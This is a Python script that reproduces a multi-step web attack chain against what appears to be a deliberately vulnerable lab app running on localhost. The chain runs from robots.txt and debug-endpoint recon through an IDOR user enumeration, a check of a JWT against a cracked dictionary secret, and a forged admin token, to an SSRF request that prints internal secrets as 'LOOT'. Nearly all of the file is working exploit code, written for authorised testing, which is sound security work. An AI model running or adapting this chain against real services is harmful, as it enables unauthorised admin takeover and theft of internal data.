#!/usr/bin/env python3
"""Deterministic reproduction of the attack chain found by attack-path-chainer.
Chain: recon_robots -> probe_debug -> read_spec -> register_login -> idor_enum -> crack_jwt -> forge_admin -> ssrf_internal
Usage: python repro.py [BASE_URL]   (default http://127.0.0.1:8080)   -- authorised lab use only
"""
import base64, hashlib, hmac, json, sys

import httpx

def b64(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
def unb64(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
def bearer(t): return {"Authorization": f"Bearer {t}"}
def jwt_sign(claims, secret):
    h = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode()); p = b64(json.dumps(claims).encode())
    return f"{h}.{p}.{b64(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha256).digest())}"

facts = {}
c = httpx.Client(base_url=sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080", timeout=10)


# --- recon_robots: robots.txt reveals hidden paths
r = c.get("/robots.txt"); assert "/debug/config" in r.text
print("[ok] recon_robots")

# --- probe_debug: Exposed debug endpoint leaks internal topology
cfg = c.get("/debug/config").json()
facts["internal.billing"] = cfg["upstreams"]["billing"]
print("[ok] probe_debug")

# --- read_spec
assert "GET /api/admin/fetch?url=" in c.get("/api/spec").json()["endpoints"]
print("[ok] read_spec")

# --- register_login
c.post("/api/register", json={'username': 'apc-probe', 'password': 'apc-probe-pw-1'})
facts["user_jwt"] = c.post("/api/login", json={'username': 'apc-probe', 'password': 'apc-probe-pw-1'}).json()["token"]
print("[ok] register_login")

# --- idor_enum: IDOR: any user can read any profile
u = c.get("/api/users/1", headers=bearer(facts["user_jwt"])).json()
assert u["role"] == "admin"; facts["admin_id"] = u["id"]
print("[ok] idor_enum")

# --- crack_jwt: JWT signed with a dictionary word
SECRET = 'sunshine1'   # cracked offline from the user token
assert jwt_sign(json.loads(unb64(facts["user_jwt"].split(".")[1])), SECRET) == facts["user_jwt"]
print("[ok] crack_jwt")

# --- forge_admin: Privilege escalation via forged JWT
facts["admin_jwt"] = jwt_sign({"sub": facts["admin_id"], "role": "admin"}, SECRET)
assert c.get("/api/me", headers=bearer(facts["admin_jwt"])).json()["role"] == "admin"
print("[ok] forge_admin")

# --- ssrf_internal: SSRF to internal billing service
r = c.get("/api/admin/fetch", params={"url": facts["internal.billing"] + "/internal/secrets"},
          headers=bearer(facts["admin_jwt"]))
loot = json.loads(r.json()["body"]); print("LOOT:", loot)
assert "flag" in loot
print("[ok] ssrf_internal")

print("CHAIN REPRODUCED")
